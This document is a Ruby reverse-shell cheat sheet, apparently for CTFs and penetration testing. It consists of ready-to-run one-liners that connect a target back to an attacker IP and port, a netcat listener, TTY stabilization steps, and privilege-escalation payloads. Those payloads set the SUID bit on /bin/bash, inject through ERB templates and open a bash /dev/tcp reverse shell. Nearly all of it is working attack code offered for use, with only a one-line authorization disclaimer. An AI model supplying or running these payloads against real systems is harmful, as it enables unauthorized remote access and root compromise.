# Ruby Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Ruby turns up on dev-flavored boxes and anything running a Rails stack.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the one-liner on the target.

```ruby
ruby -rsocket -e'f=TCPSocket.open("IP",PORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

If the target is Windows and lacks `/bin/sh`, use the fork-free loop instead.

```ruby
ruby -rsocket -e 'c=TCPSocket.new("IP","PORT");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a `.rb` script runs as root, or an ERB template or `YAML.load` takes your input, use one of these.

Inside a ruby script run as root:

```ruby
system('chmod +s /bin/bash')
```

Local shell when you can trigger it with a terminal:

```ruby
exec('/bin/bash')
```

ERB template sink:

```ruby
<%= system('chmod +s /bin/bash') %>
```

Reverse shell:

```ruby
system('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"')
```
